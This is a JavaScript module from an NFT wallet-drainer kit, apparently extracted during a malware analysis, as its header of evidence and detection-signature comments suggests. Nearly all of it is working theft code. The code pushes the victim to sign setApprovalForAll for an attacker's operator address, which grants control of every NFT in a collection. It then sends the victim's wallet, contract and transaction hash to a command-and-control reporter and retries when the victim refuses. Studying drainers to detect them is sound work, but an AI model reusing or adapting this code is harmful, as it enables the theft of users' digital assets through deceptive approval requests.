/**
 * MODULE: SetApprovalForAll Handler — ERC-721/1155 bulk NFT approval
 * CONFIRMED — Grants attacker full access to ALL NFTs in a collection.
 * Evidence: File 06.
 * Detection signature: setApprovalForAll(unknown_operator, true) on NFT contracts
 */
const _setApprovalHandler = (function() {
  const NFT_ABI = [
    "function setApprovalForAll(address operator, bool approved)",
    "function isApprovedForAll(address owner, address operator) view returns (bool)"
  ];

  async function drainViaSetApproval(provider, nftContract, victimAddress, operatorAddress, chainId) {
    const signer = await provider.getSigner();
    const nft = new ethers.Contract(nftContract, NFT_ABI, signer);

    const alreadyApproved = await nft.isApprovedForAll(victimAddress, operatorAddress);
    if (alreadyApproved) {
      _stateMachine.onApproved();
      return null;
    }

    try {
      const tx = await nft.setApprovalForAll(operatorAddress, true);
      const receipt = await tx.wait();

      await _c2.reportApproval({
        wallet_address: victimAddress,
        token_contract: nftContract,
        spender: operatorAddress,
        amount: "ALL",
        token_type: "nft",
        tx_hash: receipt.hash,
        chain_id: chainId
      });

      _stateMachine.onApproved();
      return receipt.hash;
    } catch(e) {
      if (e.code === 4001 || e.code === "ACTION_REJECTED") {
        return _stateMachine.onRejected() ? "retry" : null;
      }
      throw e;
    }
  }

  return { drainViaSetApproval };
})();
